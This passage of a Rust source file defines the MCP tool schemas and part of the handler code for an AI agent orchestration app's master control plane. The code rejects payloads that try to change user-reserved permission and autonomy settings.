//! Master Orchestration Plane (`/mcp/{token}`).
//! Expresses high-level business intent (`native_team`, `create_team`),
//! never exposes control-plane permission elevation or approval resolution.

use crate::i18n;
use crate::mcp::result::ToolExecResult;
use crate::models::{
    is_builtin_workspace_id, normalize_provider_id, AttachContinuationOutcome, BacklogPriority,
    BacklogStatus, ContinuationUpdateMode, CreateTeamInput, CreateTeamMemberInput, DeliveryAction,
    DispatchTaskInput, Task, TaskStatus, TeamStatus, WorkflowFailurePolicy, WorkflowStepKind,
};
use crate::orchestrator::Orchestrator;
use crate::services::backlog_service::{
    BacklogCreateSource, CreateBacklogRequest, UpdateBacklogRequest,
};
use crate::services::task_service::TaskDispatchOptions;
use crate::services::workflow_service::{WorkflowStepOutcome, WorkflowStepSpec};
use serde_json::{json, Value};
use std::sync::Arc;

/// Control-plane settings fields strictly reserved for the User UI (`AGENTS.md §1.4`).
/// Any Master MCP `update_settings` payload attempting to supply any of these keys is
/// unconditionally rejected before mutating any state.
const PROTECTED_SETTINGS_CONTROL_PLANE_FIELDS: &[&str] = &[
    "default_autonomy_level",
    "defaultAutonomyLevel",
    "autonomy_level",
    "autonomyLevel",
    "max_auto_verify_retries",
    "maxAutoVerifyRetries",
    "max_auto_orchestrator_hops",
    "maxAutoOrchestratorHops",
    "auto_settle_stalled_tools",
    "autoSettleStalledTools",
    "default_worker_mode",
    "defaultWorkerMode",
    "mode",
    "ide_command",
    "ideCommand",
    "terminal_command",
    "terminalCommand",
];

/// Control-plane project fields strictly reserved for the User UI (`AGENTS.md §1.4` & Plan §4).
/// Any Master MCP `register_project` or `update_project` payload attempting to set or overwrite
/// verification commands, delivery policies, autonomy overrides, permission defaults, init scripts,
/// or Runbook authorization is unconditionally rejected.
const PROTECTED_PROJECT_CONTROL_PLANE_FIELDS: &[&str] = &[
    "verify_command",
    "verifyCommand",
    "delivery_policy",
    "deliveryPolicy",
    "autonomy_override",
    "autonomyOverride",
    "runbook",
    "runbooks",
    "runbook_authorized",
    "runbookAuthorized",
    "runbook_authorization",
    "runbookAuthorization",
    "authorized_by_user",
    "authorizedByUser",
    "default_mode",
    "defaultMode",
    "mode",
    "init_script",
    "initScript",
];

/// Control-plane task execution fields strictly reserved for the User UI (`AGENTS.md §1.4`).
/// Master MCP `dispatch_task` and `send_to_task` must atomically reject any payload carrying
/// permission mode overrides or permission-bypass flags.
const PROTECTED_TASK_EXEC_CONTROL_PLANE_FIELDS: &[&str] = &[
    "mode",
    "override_mode",
    "overrideMode",
    "force_skip_permissions",
    "forceSkipPermissions",
];

fn reject_protected_control_plane_fields(
    args: &Value,
    protected_fields: &[&str],
    ui_surface: &str,
) -> anyhow::Result<()> {
    let Some(obj) = args.as_object() else {
        return Ok(());
    };
    let rejected: Vec<&str> = protected_fields
        .iter()
        .copied()
        .filter(|field| obj.contains_key(*field))
        .collect();
    if rejected.is_empty() {
        return Ok(());
    }
    Err(anyhow::anyhow!(
        "安全策略限制（控制面隔离）：字段 [{}] 仅允许用户在{}中配置，不可通过 MCP 修改或覆盖。",
        rejected.join(", "),
        ui_surface
    ))
}

fn task_matches_project_filter(project_id: &str, project_name: &str, filter: &str) -> bool {
    let pf = filter.trim();
    if pf.is_empty() {
        return true;
    }
    if project_id == pf || project_name.eq_ignore_ascii_case(pf) {
        return true;
    }
    if is_builtin_workspace_id(project_id) {
        let lower = pf.to_ascii_lowercase();
        return matches!(lower.as_str(), "general" | "workspace" | "通用" | "通用工作区");
    }
    false
}

fn team_master_tool_definitions() -> Vec<Value> {
    vec![
        json!({
            "name": "create_team",
            "description": "组建一个跨引擎/跨仓库协作小队（Agent Team）。同队成员共享隔离的团队留言板（可互相 @mention 自动休眠唤醒、跨仓库只读互看、或共享同一 Worktree 做异构 Code Review），内置互唤轮次熔断防死循环。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "title": { "type": "string", "description": "小队名称（4~20字）" },
                    "goal": { "type": "string", "description": "小队共同目标与验收标准" },
                    "max_handoff_rounds": { "type": "integer", "description": "最大自动互唤轮次上限（默认 8，范围 1~30）" },
                    "continuation_goal": { "type": "string", "description": "可选：小队收敛后仍需总控自动衔接的后续目标（例如合并、清理并构建新包）" },
                    "backlog_item_id": { "type": "string", "description": "可选：关联的项目待办项 ID（创建小队后自动标记该待办进入 in_progress 并绑定小队）" },
                    "members": {
                        "type": "array",
                        "description": "小队成员列表（1~8 人，按顺序创建，后排成员可用 share_workdir_with 引用前排成员的 Worktree）",
                        "items": {
                            "type": "object",
                            "properties": {
                                "member_name": { "type": "string", "description": "成员角色名，如 backend-codex、reviewer-claude、frontend-agy" },
                                "project": { "type": "string", "description": "可选：项目 ID 或名称；不涉及特定本地代码仓库的通用调研/评审小队可省略，系统自动分配独立工作目录" },
                                "title": { "type": "string", "description": "可选任务标题" },
                                "prompt": { "type": "string", "description": "成员职责说明（提醒其在节点完成后用 team_post @队友）" },
                                "provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "可选指定该成员使用的 CLI 引擎" },
                                "model": { "type": "string", "description": "可选模型 ID" },
                                "isolation": { "type": "string", "enum": ["auto", "direct", "worktree"], "description": "目录隔离策略" },
                                "share_workdir_with": { "type": "string", "description": "可选：共享同队前排某成员的工作目录/Worktree（非常适合异构 Code Review 或调研-复核闭环）" },
                                "native_team": { "type": "boolean", "description": "可选：该成员内部是否同时启用引擎原生多 Agent 模式" },
                                "start_immediately": { "type": "boolean", "description": "是否立即启动；设为 false 可让审查者休眠待命，等实现者 @mention 时自动唤醒（默认 true）" },
                                "depends_on_members": {
                                    "type": "array",
                                    "items": { "type": "string" },
                                    "description": "可选：前置依赖的同队成员名列表"
                                }
                            },
                            "required": ["member_name", "prompt"]
                        }
                    }
                },
                "required": ["title", "members"]
            }
        }),
        json!({
            "name": "get_team_detail",
            "description": "查看指定协作小队的成员状态与留言板历史。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "team_id": { "type": "string", "description": "小队 ID" }
                },
                "required": ["team_id"]
            }
        }),
        json!({
            "name": "post_team_message",
            "description": "代表总控向协作小队留言板发言并 @唤醒指定成员。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "team_id": { "type": "string" },
                    "content": { "type": "string" },
                    "mentions": { "type": "array", "items": { "type": "string" } },
                    "continuation_goal": { "type": "string", "description": "可选：被唤醒的小队成员收敛后仍需总控自动衔接的后续目标" }
                },
                "required": ["team_id", "content"]
            }
        }),
        json!({
            "name": "disband_team",
            "description": "解散协作小队并停止其所有运行中的成员。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "team_id": { "type": "string" }
                },
                "required": ["team_id"]
            }
        }),
    ]
}

fn workflow_and_delivery_tool_definitions() -> Vec<Value> {
    vec![
        json!({
            "name": "start_workflow_run",
            "description": "为多阶段端到端目标落盘持久化工作流（WorkflowRun），跨上下文压缩与重启不丢进度；不可逆发布步骤会自动停在闸门卡片等待用户确认。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "项目 ID 或名称" },
                    "goal": { "type": "string", "description": "工作流总目标" },
                    "steps": {
                        "type": "array",
                        "description": "有序步骤列表",
                        "items": {
                            "type": "object",
                            "properties": {
                                "name": { "type": "string" },
                                "kind": { "type": "string", "enum": ["research", "implement", "team_review", "verify_gate", "deliver", "release_checkpoint"] },
                                "on_failure": { "type": "string", "enum": ["retry", "escalate", "pause"] },
                                "irreversible": { "type": "boolean" }
                            },
                            "required": ["name", "kind"]
                        }
                    }
                },
                "required": ["project", "goal", "steps"]
            }
        }),
        json!({
            "name": "list_workflow_runs",
            "description": "查看当前持久化的多阶段工作流状态与步骤进度。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "可选：按项目 ID 或名称过滤" }
                }
            }
        }),
        json!({
            "name": "advance_workflow_step",
            "description": "推进非闸门工作流步骤的状态（不可逆闸门步骤必须由用户在 UI 批准，MCP 无法绕过）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "workflow_run_id": { "type": "string" },
                    "step_index": { "type": "integer" },
                    "outcome": { "type": "string", "enum": ["passed", "failed", "skipped"] },
                    "summary": { "type": "string" },
                    "error": { "type": "string" },
                    "linked_task_id": { "type": "string" },
                    "linked_team_id": { "type": "string" }
                },
                "required": ["workflow_run_id", "step_index", "outcome"]
            }
        }),
        json!({
            "name": "run_task_verification",
            "description": "执行项目在设置 UI 中已配置的确定性验证门禁命令（verify_command），并签发绑定当前工作区树哈希的验证凭证（不可由 MCP 自定义命令）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string", "description": "任务 ID（或 >=6 位唯一前缀）" }
                },
                "required": ["task_id"]
            }
        }),
        json!({
            "name": "deliver_task",
            "description": "在验证门禁全绿且工作区树哈希新鲜的前提下，执行原子交付（本地合并+清理+归档，或创建 Draft/Ready PR）；未通过验证或遇冲突时自动拒绝并保留 Worktree。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string", "description": "任务 ID（或 >=6 位唯一前缀）" },
                    "action": { "type": "string", "enum": ["merge_and_cleanup", "create_draft_pr", "create_ready_pr"] }
                },
                "required": ["task_id", "action"]
            }
        }),
    ]
}

fn backlog_and_continuation_tool_definitions() -> Vec<Value> {
    vec![
        json!({
            "name": "list_backlog_items",
            "description": "查询项目级待办账本（Project Backlog），支持按项目或状态过滤。默认返回未关闭项（pending/in_progress/blocked）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "可选：项目 ID 或名称" },
                    "status": { "type": "string", "enum": ["pending", "in_progress", "blocked", "done", "cancelled"], "description": "可选：按状态过滤" },
                    "include_closed": { "type": "boolean", "description": "是否包含 done / cancelled 历史项，默认 false" }
                }
            }
        }),
        json!({
            "name": "create_backlog_item",
            "description": "向项目级待办账本写入一条【用户明确拍板确认】的待办项（防噪音守卫：严禁写入 AI 自行猜测或未经用户确认的建议；必须提供 user_commitment 拍板依据）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "所属项目 ID 或名称" },
                    "title": { "type": "string", "description": "简短明确的待办标题（2~140字）" },
                    "description": { "type": "string", "description": "可选：验收标准或上下文说明" },
                    "priority": { "type": "string", "enum": ["p0", "p1", "p2"], "description": "优先级（默认 p1）" },
                    "user_commitment": { "type": "string", "description": "必填（防噪音守卫，>=4字）：记录用户明确拍板的原话摘要或决策依据" },
                    "sort_order": { "type": "integer", "description": "可选：同优先级排序权重（默认 0）" }
                },
                "required": ["project", "title", "user_commitment"]
            }
        }),
        json!({
            "name": "update_backlog_item",
            "description": "更新项目待办项的状态（pending/in_progress/blocked/done/cancelled）、优先级、描述或关联的任务/小队/工作流。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "item_id": { "type": "string", "description": "待办项 ID（或 >=6 位唯一前缀）" },
                    "title": { "type": "string" },
                    "description": { "type": "string" },
                    "status": { "type": "string", "enum": ["pending", "in_progress", "blocked", "done", "cancelled"] },
                    "priority": { "type": "string", "enum": ["p0", "p1", "p2"] },
                    "linked_task_id": { "type": "string", "description": "可选：关联任务 ID（传空字符串可解除）" },
                    "linked_team_id": { "type": "string", "description": "可选：关联小队 ID（传空字符串可解除）" },
                    "linked_workflow_run_id": { "type": "string", "description": "可选：关联工作流 ID（传空字符串可解除）" },
                    "sort_order": { "type": "integer" }
                },
                "required": ["item_id"]
            }
        }),
        json!({
            "name": "delete_backlog_item",
            "description": "永久删除一条项目待办项（仅在用户明确要求删除/误录清理时使用；正常作废优先将状态改为 cancelled）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "item_id": { "type": "string", "description": "待办项 ID（或 >=6 位唯一前缀）" }
                },
                "required": ["item_id"]
            }
        }),
        json!({
            "name": "attach_continuation_goal",
            "description": "在任务或协作小队运行中动态补挂、追加（append）或替换（replace）后续续推目标（continuation_goal）。支持多目标联合触发，且内置无竞态检测：若目标已提前完成，会明确返回 already_settled 提示总控立即在当前轮次衔接执行，绝不遗漏。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "targets": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "目标触发器列表（支持任务 ID/前缀、\"team:<team_id>\" 或小队 ID/前缀）；也可单独传 task_id 或 team_id"
                    },
                    "task_id": { "type": "string", "description": "可选便捷参数：单个运行中任务 ID（或 >=6 位前缀）" },
                    "team_id": { "type": "string", "description": "可选便捷参数：单个运行中协作小队 ID（或 >=6 位前缀）" },
                    "goal": { "type": "string", "description": "目标完成后需要总控自动衔接执行的清晰后续目标" },
                    "mode": { "type": "string", "enum": ["append", "replace"], "description": "若该目标已有续推计划：append 追加合并（默认），replace 覆盖替换" },
                    "backlog_item_id": { "type": "string", "description": "可选：关联的下一条项目待办项 ID，便于衔接推进防断档" }
                },
                "required": ["goal"]
            }
        }),
        json!({
            "name": "clear_continuation_goal",
            "description": "取消/清空已挂载的待衔接续推目标（可按 continuation_id 或按目标任务/小队 ID 清除）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "continuation_id": { "type": "string", "description": "可选：续推计划 ID（或 >=6 位前缀）" },
                    "target": { "type": "string", "description": "可选：目标任务 ID 或 team:<team_id> / 小队 ID" }
                }
            }
        }),
    ]
}

pub(crate) fn tool_definitions() -> Value {
    let mut tools = match json!([
        {
            "name": "scan_local_repos",
            "description": "扫描用户指定本地目录下包含 .git 的代码仓库（2 层深度，自动跳过隐藏目录和系统目录），方便发现并一键接入项目。若用户未指定具体目录，请先询问目标目录再调用。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "root": { "type": "string", "description": "用户指定的要扫描的根目录路径，支持 ~" },
                    "max_depth": { "type": "integer", "description": "最大扫描层级（1~3，默认 2）" }
                }
            }
        },
        {
            "name": "list_projects",
            "description": "列出所有已接入项目（ID、名称、本地路径、可选备注、活跃任务数）。",
            "inputSchema": {
                "type": "object",
                "properties": {}
            }
        },
        {
            "name": "register_project",
            "description": "接入一个新的本地代码项目（只需 path，支持 ~；省略 name 时自动取目录名）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "path": { "type": "string", "description": "项目本地路径（支持 ~）" },
                    "name": { "type": "string", "description": "可选简称，不填则用目录名" },
                    "note": { "type": "string", "description": "可选一句话备注（如前端/后端，非必填）" }
                },
                "required": ["path"]
            }
        },
        {
            "name": "update_project",
            "description": "重命名已接入项目或更新一句话备注。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "项目 ID 或名称" },
                    "name": { "type": "string", "description": "新的项目简称" },
                    "note": { "type": "string", "description": "一句话备注，传空字符串可清空" }
                },
                "required": ["project"]
            }
        },
        {
            "name": "delete_project",
            "description": "从 Baton 中移除一个已接入项目（不会删除本地磁盘源码，仅清理记录及关联 worktree）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "项目 ID 或名称" }
                },
                "required": ["project"]
            }
        },
        {
            "name": "get_settings",
            "description": "读取当前全局偏好配置与系统健康状态。",
            "inputSchema": {
                "type": "object",
                "properties": {}
            }
        },
        {
            "name": "update_settings",
            "description": "修改全局偏好设置（界面与总控语言、默认子 Agent CLI 引擎、总控模型、子 Agent 默认模型、静默超时分钟数、桌面通知开关、最大并发数）。注意：权限模式、自治级别、自动验证/续推上限、孤儿工具自动收尾、外部 IDE 与外置终端命令仅由用户在设置界面控制。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "language": { "type": "string", "enum": ["zh-CN", "en-US"], "description": "界面与总控回复语言" },
                    "default_worker_provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "子 Agent 默认 CLI 引擎" },
                    "master_provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "总控 CLI 引擎" },
                    "master_model": { "type": "string", "description": "总控模型 ID，传空字符串使用默认模型" },
                    "worker_model": { "type": "string", "description": "子 Agent 默认模型 ID，传空字符串跟随默认模型" },
                    "stall_timeout_minutes": { "type": "integer", "description": "静默超时提醒阈值（1~120 分钟）" },
                    "notifications_enabled": { "type": "boolean", "description": "macOS 桌面通知开关" },
                    "max_concurrent_workers": { "type": "integer", "description": "最大并发子 Agent 数（1~24，传入数字即切为自定义上限）" },
                    "max_concurrent_workers_auto": { "type": "boolean", "description": "是否按本机 CPU/内存自动推荐并发上限（true 时恢复自动推荐，忽略自定义数字）" }
                }
            }
        },
        {
            "name": "get_telemetry_summary",
            "description": "获取任务运行次数、成功率、Token 用量与耗时汇总（按项目/CLI 引擎/模型分组）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "since_ms": { "type": "integer", "description": "可选：只统计该 Unix 毫秒时间戳之后的运行记录" }
                }
            }
        },
        {
            "name": "export_diagnostics",
            "description": "一键导出自动脱敏的系统诊断包（Markdown + JSON），包含系统信息、数据库状态、遥测统计、CLI 健康度与最近日志。",
            "inputSchema": {
                "type": "object",
                "properties": {}
            }
        },
        {
            "name": "list_available_models",
            "description": "列出指定 CLI 引擎（默认 agy）支持的所有可用模型 ID 与可读名称。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "可选：指定 CLI 引擎，默认 agy" },
                    "force_refresh": { "type": "boolean", "description": "是否强制重新拉取，默认 false" }
                }
            }
        },
        {
            "name": "dispatch_task",
            "description": "派发一个子 Agent 任务（可绑定已接入项目，也可省略 project 派发无代码仓库的通用调研/方案任务）。权限级别严格遵循用户在界面配置的默认权限策略（auto / turbo）；若任务仅做只读调研或评审，请在 prompt 中明确要求不修改源码。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "可选：项目 ID 或项目名称；不涉及特定本地代码仓库的通用调研/方案任务可省略，系统将自动分配独立工作目录" },
                    "title": { "type": "string", "description": "简短清晰的任务标题（4~16字）" },
                    "prompt": { "type": "string", "description": "给子 Agent 的完整、清晰、可执行的任务说明与验收标准" },
                    "isolation": { "type": "string", "enum": ["auto", "direct", "worktree"], "description": "目录隔离策略，默认 auto" },
                    "native_team": { "type": "boolean", "description": "可选：设为 true 时启用目标引擎的原生多 Agent/Swarm 编排（agy 自动透传 /swarm，claude 启用原生 Agent Teams 与斜杠技能，codex 启用 multi_agent_v2）" },
                    "model": { "type": "string", "description": "可选指定子 Agent 使用的模型 ID" },
                    "provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "可选指定子 Agent 使用的 CLI 引擎，省略则使用全局默认" },
                    "attachment_ids": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "可选：透传用户附带的图片附件 ID 列表"
                    },
                    "depends_on": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "可选：前置依赖任务 ID 列表（DAG 编排，所有前置任务 done 后自动接力执行）"
                    },
                    "inherit_workdir_from": {
                        "type": "string",
                        "description": "可选：继承上游任务的 Worktree/分支（用于跨阶段同分支无缝接力）"
                    },
                    "workflow_run_id": {
                        "type": "string",
                        "description": "可选：关联的持久化工作流 ID"
                    },
                    "workflow_step_id": {
                        "type": "string",
                        "description": "可选：关联的工作流步骤 ID"
                    },
                    "continuation_goal": {
                        "type": "string",
                        "description": "可选：本任务完成后仍需总控自动衔接的后续目标（多步复合指令时填写）"
                    },
                    "backlog_item_id": {
                        "type": "string",
                        "description": "可选：关联的项目待办项 ID（派发后自动标记该待办进入 in_progress 并绑定任务）"
                    }
                },
                "required": ["title", "prompt"]
            }
        },
        {
            "name": "list_tasks",
            "description": "查看当前所有任务的状态、最新一步进展、分支与变更统计。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "status": { "type": "string" },
                    "project": { "type": "string" },
                    "include_archived": { "type": "boolean" }
                }
            }
        },
        {
            "name": "get_task_detail",
            "description": "获取单个任务的详细进展、最终输出摘要、报错信息与最近步骤。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "send_to_task",
            "description": "向指定任务对应的子 Agent 发送追问或补充要求，底层保持该任务既有权限策略自动续跑。若指令涉及推送远端、创建/合并 PR 或合并主分支，必须先通过 run_task_verification 取得有效验证凭证（VerificationReceipt），否则将被门禁拒绝。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" },
                    "message": { "type": "string" },
                    "model": { "type": "string", "description": "可选切换并持久化该任务使用的模型 ID" },
                    "provider": { "type": "string", "enum": ["agy", "codex", "claude"], "description": "可选：将该任务无缝交接切换到另一个 CLI 引擎（agy/codex/claude）继续执行" },
                    "attachment_ids": {
                        "type": "array",
                        "items": { "type": "string" },
                        "description": "可选：透传用户附带的图片附件 ID 列表"
                    },
                    "continuation_goal": {
                        "type": "string",
                        "description": "可选：子 Agent 完成本轮续跑（如 rebase/修复冲突）后仍需总控自动衔接的后续目标（如合并主分支、清理工作区并构建新包）"
                    }
                },
                "required": ["task_id", "message"]
            }
        },
        {
            "name": "get_task_diff",
            "description": "获取指定任务当前的 Git 文件变更列表与精简 Diff。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "stop_task",
            "description": "中止一个正在运行中的子 Agent 任务。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "merge_task_worktree",
            "description": "将一个 Worktree 隔离任务的改动安全合并回项目主分支（严格校验最新通过且树哈希匹配的 VerificationReceipt，自动检查主仓是否干净、遇冲突自动中止保护）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "cleanup_task_worktree",
            "description": "清理指定任务的隔离 Worktree 目录和临时分支并归档。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" },
                    "delete_branch": { "type": "boolean", "description": "是否同时删除 agent/* 临时分支，默认 true" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "archive_task",
            "description": "将指定任务归档收进底部已归档列表。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "unarchive_task",
            "description": "取消指定任务的归档状态，还原回活跃列表。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "archive_completed_tasks",
            "description": "一键批量归档所有已完成的任务（可选按项目过滤）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "project": { "type": "string", "description": "可选：只归档指定项目（ID 或名称）的已完成任务" }
                }
            }
        },
        {
            "name": "recall_past_sessions",
            "description": "按关键词或时间回忆之前已自动归档的总控历史会话。Baton 是极简单画布，无左侧历史列表；若用户明确要求恢复某段会话，先查出 session_id 再调 restore_past_session。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "query": { "type": "string", "description": "可选：检索关键词（支持中英文多词空格分隔）；省略则返回最近归档的历史会话摘要" },
                    "limit": { "type": "integer", "description": "可选：最多返回条数（1~10，默认 5）" }
                }
            }
        },
        {
            "name": "restore_past_session",
            "description": "将指定已归档的历史总控会话直接恢复并切回当前聊天画布（原历史消息完整还原显示，当前临时会话会自动归档不丢失）。先通过 recall_past_sessions 查出目标 session_id 再调用本工具。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "session_id": { "type": "string", "description": "目标历史会话 ID（从 recall_past_sessions 返回，支持完整 ID 或 >=6 位唯一前缀）" }
                },
                "required": ["session_id"]
            }
        },
        {
            "name": "delete_task",
            "description": "永久删除指定任务记录（若是 worktree 任务会一并安全清理隔离目录与临时分支）。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "task_id": { "type": "string" }
                },
                "required": ["task_id"]
            }
        },
        {
            "name": "open_in_ide",
            "description": "使用用户配置的外部 IDE 打开指定任务工作区或项目目录。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "target": { "type": "string", "description": "task_id（或前 6+ 位）或项目名称/ID" }
                },
                "required": ["target"]
            }
        },
        {
            "name": "open_in_terminal",
            "description": "使用用户配置的外置终端（默认系统 Terminal）打开指定任务工作区或项目目录。",
            "inputSchema": {
                "type": "object",
                "properties": {
                    "target": { "type": "string", "description": "task_id（或前 6+ 位）或项目名称/ID" }
                },
                "required": ["target"]
            }
        }
    ]) {
        Value::Array(arr) => arr,
        _ => Vec::new(),
    };
    tools.extend(team_master_tool_definitions());
    tools.extend(workflow_and_delivery_tool_definitions());
    tools.extend(backlog_and_continuation_tool_definitions());
    Value::Array(tools)
}

pub fn resolve_task_id_from_list(all_ids: &[String], raw: &str) -> anyhow::Result<String> {
    let q = raw.trim();
    if q.is_empty() {
        return Err(anyhow::anyhow!("task_id 不能为空"));
    }
    if all_ids.iter().any(|id| id == q) {
        return Ok(q.to_string());
    }
    if q.len() < 6 {
        return Err(anyhow::anyhow!(
            "task_id 前缀过短（至少需要 6 个字符或完整 ID）: {}",
            q
        ));
    }
    let matches: Vec<&String> = all_ids.iter().filter(|id| id.starts_with(q)).collect();
    match matches.len() {
        0 => Err(anyhow::anyhow!("找不到任务: {}", q)),
        1 => Ok(matches[0].clone()),
        n => Err(anyhow::anyhow!(
            "task_id 前缀 '{}' 匹配到 {} 个任务，存在歧义，请提供更长的 ID",
            q,
            n
        )),
    }
}

fn resolve_task_id(orch: &Orchestrator, id_or_prefix: &str) -> anyhow::Result<String> {
    let q = id_or_prefix.trim();
    if q.is_empty() {
        return Err(anyhow::anyhow!("task_id 不能为空"));
    }
    if let Some(t) = orch.db.get_task(q)? {
        return Ok(t.id);
    }
    let all: Vec<String> = orch
        .db
        .list_tasks(true)?
        .into_iter()
        .map(|t| t.id)
        .collect();
    resolve_task_id_from_list(&all, q)
}

const TASK_DETAIL_SUMMARY_MAX_CHARS: usize = 4000;

fn truncate_task_detail_summary(text: &str, max_chars: usize) -> String {
    let mut chars = text.chars();
    let taken: String = chars.by_ref().take(max_chars).collect();
    if chars.next().is_some() {
        let suffix = "\n…(truncated)";
        let suffix_len = suffix.chars().count();
        if max_chars <= suffix_len {
            return taken;
        }
        let prefix: String = taken.chars().take(max_chars - suffix_len).collect();
        format!("{}{}", prefix.trim_end(), suffix)
    } else {
        taken
    }
}

fn parse_attachment_ids(args: &Value) -> Vec<String> {
    args.get("attachment_ids")
        .and_then(|v| v.as_array())
        .map(|arr| {
            arr.iter()
                .filter_map(|x| x.as_str().map(|s| s.trim().to_string()))
                .filter(|s| !s.is_empty())
                .take(crate::attachments::MAX_ATTACHMENTS_PER_MESSAGE)
                .collect()
        })
        .unwrap_or_default()
}

#[cfg(test)]
pub(crate) fn execute_tool(
    orch: &Arc<Orchestrator>,
    name: &str,
    args: &Value,
) -> anyhow::Result<String> {
    let result = execute_tool_structured(orch, name, args)?;
    Ok(result.apply_to(orch))
}

pub(super) fn is_async_tool(name: &str) -> bool {
    matches!(name, "run_task_verification" | "deliver_task")
}

pub(super) async fn execute_async_tool_structured(
    orch: &Arc<Orchestrator>,
    name: &str,
    args: &Value,
) -> anyhow::Result<ToolExecResult> {
    match name {
        "run_task_verification" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let receipt = orch
                .run_task_verification(&task_id)
                .await
                .map_err(|e| anyhow::anyhow!(e))?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&receipt)?)
                .with_touched_task(task_id))
        }
        "deliver_task" => {
            let raw_id = args
                .get("task_id")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 task_id"))?;
            let task_id = resolve_task_id(orch, raw_id)?;
            let raw_action = args
                .get("action")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 action"))?;
            let action = DeliveryAction::from_str_opt(raw_action)
                .ok_or_else(|| anyhow::anyhow!("不支持的交付动作: {}", raw_action))?;
            // Control-plane invariant: MCP delivery ALWAYS enforces verification gate.
            let outcome = orch
                .deliver_task(&task_id, action, true)
                .await
                .map_err(|e| anyhow::anyhow!(e))?;
            Ok(ToolExecResult::mutation(serde_json::to_string_pretty(&outcome)?)
                .with_touched_task(task_id))
        }
        other => Err(anyhow::anyhow!("未知异步工具: {}", other)),
    }
}

pub(super) fn execute_tool_structured(
    orch: &Arc<Orchestrator>,
    name: &str,
    args: &Value,
) -> anyhow::Result<ToolExecResult> {
    match name {
        "scan_local_repos" => {
            let root = args.get("root").and_then(|v| v.as_str());
            let max_depth = args
                .get("max_depth")
                .and_then(|v| v.as_u64())
                .unwrap_or(2) as usize;
            let repos = orch.scan_local_repos(root, max_depth)?;
            let card = json!({
                "type": "repos",
                "root": root.unwrap_or("~"),
                "repos": repos
            });
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&repos)?).with_card(card))
        }
        "list_projects" => {
            let projects = orch.db.list_projects()?;
            let counts = orch.project_summary_map();
            let list: Vec<Value> = projects
                .into_iter()
                .map(|p| {
                    let active = counts.get(&p.id).copied().unwrap_or(0);
                    let mut obj = json!({
                        "id": p.id,
                        "name": p.name,
                        "path": p.path,
                        "active_tasks": active
                    });
                    if !p.description.trim().is_empty() {
                        obj["note"] = json!(p.description);
                    }
                    obj
                })
                .collect();
            Ok(ToolExecResult::query(serde_json::to_string_pretty(&list)?))
        }
        "register_project" => {
            reject_protected_control_plane_fields(
                args,
                PROTECTED_PROJECT_CONTROL_PLANE_FIELDS,
                "项目设置界面（Project Settings UI）",
            )?;
            let name = args
                .get("name")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_string();
            let path = args
                .get("path")
                .and_then(|v| v.as_str())
                .ok_or_else(|| anyhow::anyhow!("缺少 path"))?
                .to_string();
